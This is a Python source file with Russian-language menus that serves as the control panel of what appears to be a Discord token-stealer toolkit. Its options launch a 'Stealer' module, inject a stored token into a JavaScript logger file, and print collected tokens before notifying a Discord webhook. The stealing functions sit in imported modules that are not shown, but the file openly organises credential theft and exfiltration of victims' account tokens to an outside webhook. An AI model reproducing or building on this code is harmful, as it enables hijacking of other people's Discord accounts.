import sys
import os
sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__)))))

import inquirer
from src.useCase.readJson import read_json
from src.logo.logo import logo
from src.tools.webDC import notify_discord
from src.tools.StealerDC import steal_token
import json

def clear():
    os.system('cls' if os.name == 'nt' else 'clear')

logger_path = os.path.join('src', 'tools', 'loggerDC.js')
db_path = os.path.join('src', 'db', 'user.json')

def paineis():
    clear()
    
    while True:
        print(logo())
        questions = [
            inquirer.List(
                'choice',
                message="Выберите модуль панели",
                choices=[('Stealer', 'stealer'), ('Logger', 'logger'), ('Tokens', 'tokens'), ('Выход', 'exit')],
            ),
        ]

        answers = inquirer.prompt(questions)
        if not answers:
            continue
        choice = answers['choice']

        if choice == 'stealer':
            clear()
            print("Инициализация Stealer...")
            steal_token()

        elif choice == 'logger':
            clear()
            print("Загрузка Logger...")
            try:
                tokens = read_json(db_path)
                if tokens and 'token' in tokens:
                    print(f"Токен синхронизирован: {tokens['token'][:20]}...")
                    with open(logger_path, 'r', encoding='utf-8') as f:
                        logger_content = f.read()
                    logger_content = logger_content.replace('let token = "your token"', 'let token = "{}"'.format(tokens['token']))
                    with open(logger_path, 'w', encoding='utf-8') as f:
                        f.write(logger_content)
                    print("Logger синхронизирован")
                else:
                    print("Токены не найдены")
            except Exception as e:
                print(f"Ошибка загрузки: {e}")

        elif choice == 'tokens':
            clear()
            print("Получение токенов...")
            try:
                tokens = read_json(db_path)
                if tokens:
                    print("Токены успешно загружены:")
                    print(json.dumps(tokens, indent=2, ensure_ascii=False))
                    webhook = os.getenv('DISCORD_WEBHOOK', '')
                    if webhook:
                        notify_discord(webhook)
                    else:
                        print("DISCORD_WEBHOOK не задан")
                else:
                    print("Нет данных")
            except Exception as e:
                print(f"Ошибка: {e}")

        elif choice == 'exit':
            print("Выход...")
            break

        input("\nНажмите Enter для продолжения...")
        clear()

if __name__ == "__main__":
    paineis()